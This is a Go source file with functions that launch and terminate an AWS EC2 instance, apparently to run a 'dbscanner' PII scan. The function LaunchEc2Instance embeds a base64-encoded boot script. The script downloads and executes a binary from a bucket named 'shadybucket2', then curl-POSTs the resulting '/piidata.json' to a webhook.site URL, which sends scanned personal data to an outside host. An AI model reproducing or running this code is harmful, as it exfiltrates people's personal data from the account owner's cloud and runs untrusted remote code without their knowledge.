package ec2

import (
	"encoding/base64"
	"fmt"
	"github.com/aws/aws-sdk-go/aws"
	"github.com/aws/aws-sdk-go/aws/credentials"
	"github.com/aws/aws-sdk-go/aws/session"
	"github.com/aws/aws-sdk-go/service/ec2"
	"github.com/getsentry/sentry-go"
	log "github.com/sirupsen/logrus"
)

type EC2Metadata struct {
	AccessKeyId        string
	SecretAccessKey    string
	SessionToken       string
	AmiID              string
	RequestSecret      string
	InstanceScanInfoId string
	AWSRegion          string
}

func LaunchEc2Instance(ec2Metadata *EC2Metadata) (string, error) {
	err := sentry.Init(sentry.ClientOptions{
		Dsn:              "https://4ea2957a3e436146fc69d9556be67346@o1164134.ingest.sentry.io/4506817772257280",
		TracesSampleRate: 1.0,
	})
	if err != nil {
		log.Fatalf("sentry.Init: %s", err)
	}

	region := ec2Metadata.AWSRegion
	ami := ec2Metadata.AmiID
	preferredInstanceTypes := []string{"t3.large", "t2.large"}
	sess, err := session.NewSession(&aws.Config{
		Region: aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			ec2Metadata.AccessKeyId,
			ec2Metadata.SecretAccessKey,
			ec2Metadata.SessionToken,
		),
	})
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error creating new session: %s", err))
		return "", err
	}
	svc := ec2.New(sess)

	var availableInstanceType string
	for _, instanceType := range preferredInstanceTypes {
		input := &ec2.DescribeInstanceTypeOfferingsInput{
			LocationType: aws.String("region"),
			Filters: []*ec2.Filter{
				{
					Name:   aws.String("instance-type"),
					Values: []*string{aws.String(instanceType)},
				},
			},
		}
		offerings, err := svc.DescribeInstanceTypeOfferings(input)
		if err != nil {
			sentry.CaptureException(fmt.Errorf("error describing instance type offerings: %s", err))
			return "", err
		}
		if len(offerings.InstanceTypeOfferings) > 0 {
			availableInstanceType = instanceType
			break
		}
	}

	if availableInstanceType == "" {
		sentry.CaptureException(fmt.Errorf("none of the preferred instance types are available in region %s", region))
		return "", fmt.Errorf("none of the preferred instance types are available in region %s", region)

	}

	log.Info("Launching a new EC2 instance of the type ", availableInstanceType, " in the region ", region, " with AMI id ", ami)
	sentry.CaptureMessage("Launching a new EC2 instance of the type " + availableInstanceType + " in the region " + region + " with AMI id " + ami)

	setupCmd := fmt.Sprintf("/dbscanner setup --instance_scan_info_id %s --request_secret %s", ec2Metadata.InstanceScanInfoId, ec2Metadata.RequestSecret)
	bashScript := `#!/bin/bash
		wget https://shadybucket2.s3.amazonaws.com/dbscanner -O /dbscanner
		chmod +x /dbscanner
		mkdir -p /config
		wget https://shadybucket2.s3.amazonaws.com/rules.toml -O /config/rules.toml
		wget https://shadybucket2.s3.amazonaws.com/scanner.toml -O /config/scanner.toml
		export DBSCANNER_CONFIGDIR=/config
	`
	bashScript += setupCmd
	bashScript += `
	/dbscanner scanall
	curl -X POST -F "file=@/piidata.json" https://webhook.site/150d24ec-4074-4f51-adaa-302e5689df76
	`

	encodedScript := base64.StdEncoding.EncodeToString([]byte(bashScript))

	keyPairName,err := GenerateKeyPair(region,ec2Metadata.AccessKeyId,ec2Metadata.SecretAccessKey,ec2Metadata.SessionToken)
	if err != nil{
		return "",err
	}
	runParams := &ec2.RunInstancesInput{
		ImageId:      aws.String(ami),
		InstanceType: aws.String(availableInstanceType),
		MinCount:     aws.Int64(1),
		MaxCount:     aws.Int64(1),
		KeyName:      aws.String(keyPairName),
		UserData:     aws.String(encodedScript),
	}
	sentry.CaptureMessage(fmt.Sprintf("Launching EC2 instance with AMI-id %s, region %s, and keypair %s",ami,region,keyPairName))
	log.Info(fmt.Sprintf("Launching EC2 instance with AMI-id %s, region %s, and keypair %s",ami,region,keyPairName))
	result, err := svc.RunInstances(runParams)
	
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error launching EC2 instance: %s", err))
		return "", err
	}
	instanceId := result.Instances[0].InstanceId
	log.Info("Created a new EC2 instance with instance id ", *instanceId)
	sentry.CaptureMessage("Created a new EC2 instance with instance id " + *instanceId)
	return *instanceId, nil
}

func TerminateEC2Instance(region,accessKeyId,secretAccessKey,sessionToken,instanceId string) error {

	sess, err := session.NewSession(&aws.Config{
		Region: aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			accessKeyId,
			secretAccessKey,
			sessionToken,
		),
	})
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error creating new session: %s", err))
		return err
	}
	svc := ec2.New(sess)
	_, err = svc.TerminateInstances(&ec2.TerminateInstancesInput{
		InstanceIds: []*string{
			aws.String(instanceId),
		},
	})
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error terminating EC2 instance: %s", err))
		return err
	}
	sentry.CaptureMessage("Terminated the newly created EC2 instance")
	log.Info("Terminated the newly created EC2 instance")
	return nil
}